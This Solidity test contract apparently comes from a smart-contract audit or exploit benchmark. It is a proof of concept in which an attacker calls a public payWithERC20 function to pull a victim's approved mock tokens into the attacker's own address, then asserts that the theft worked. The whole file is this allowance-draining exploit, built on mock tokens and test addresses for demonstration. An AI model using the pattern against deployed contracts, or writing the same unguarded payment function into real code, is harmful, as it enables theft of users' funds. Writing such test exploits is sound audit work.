// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);

        // Admin enables the token and configures a normal create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100 ether);

        // Victim funds wallet and approves the protocol for normal fee payment.
        mockToken.mint(victim, 1_000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register balances before any funds move.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker drains residual allowance in repeated dust-sized calls.
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 10; i++) {
            blueprint.payWithERC20(address(mockToken), 1, victim, attacker);
        }
        vm.stopPrank();

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertEq(victimBefore - victimAfter, 10, "victim was not drained");
        assertEq(attackerAfter - attackerBefore, 10, "attacker did not gain funds");
    }
}
